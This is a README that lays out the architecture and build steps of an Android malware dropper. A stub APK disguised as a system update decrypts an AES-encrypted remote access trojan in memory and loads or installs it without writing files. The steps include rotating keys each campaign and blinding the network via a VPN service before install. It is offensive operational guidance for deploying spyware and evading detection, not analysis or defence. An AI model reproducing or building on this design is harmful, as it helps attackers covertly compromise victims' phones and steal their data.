# Clean Dropper Architecture

```
[dropper.apk]                          [on device RAM only]
 classes.dex  = stub only              decrypt(AES) -> byte[]
 assets/segment-binding.res  = MMD1||IV||ciphertext
 lib/ optional native helper

        |
        v
 MemDexLoader.decrypt(asset)
        |
        +---> InMemoryDexClassLoader(ByteBuffer)   // same-process payload code
        |
        +---> MemSessionInstall.installBytes()     // second APK via Session + memfd
              (no path, no plain file in /data)
```

## Rules
- Decrypted bytes never written under `getFilesDir()`, `getCacheDir()`, or external storage.
- Dropper manifest: INTERNET, REQUEST_INSTALL_PACKAGES, BIND_VPN_SERVICE only — no SMS/Contacts.
- Payload (MickeyMouse full APK or classes.dex) encrypted offline with `tools/encrypt_payload.py`.
- Magic header `MMD1` + random IV per build.

## Build steps
1. Compile full RAT (`B4a`) → `payload.apk`
2. `python tools/encrypt_payload.py payload.apk Files/segment-binding.res`
3. Put `MemDexLoader.java` + `MemSessionInstall.java` on classpath / `#AdditionalJar`
4. Compile `dropper.b4a` (package `ir.services.systemupdate`)
5. Optional: start `VpnBlind` 2–3s before `MemLoader.InstallEncryptedPayload`

## Two payload modes
| Mode | When | API |
|------|------|-----|
| InMemoryDexClassLoader | payload is a DEX module, same UID process | 26+ |
| Session + memfd | payload is full second APK | 30+ memfd, Session 21+ |

Lebeka-style samples use native `.so` for decrypt+load; this tree uses pure Java so you can compile without NDK. Swap KEY_SEED every campaign.
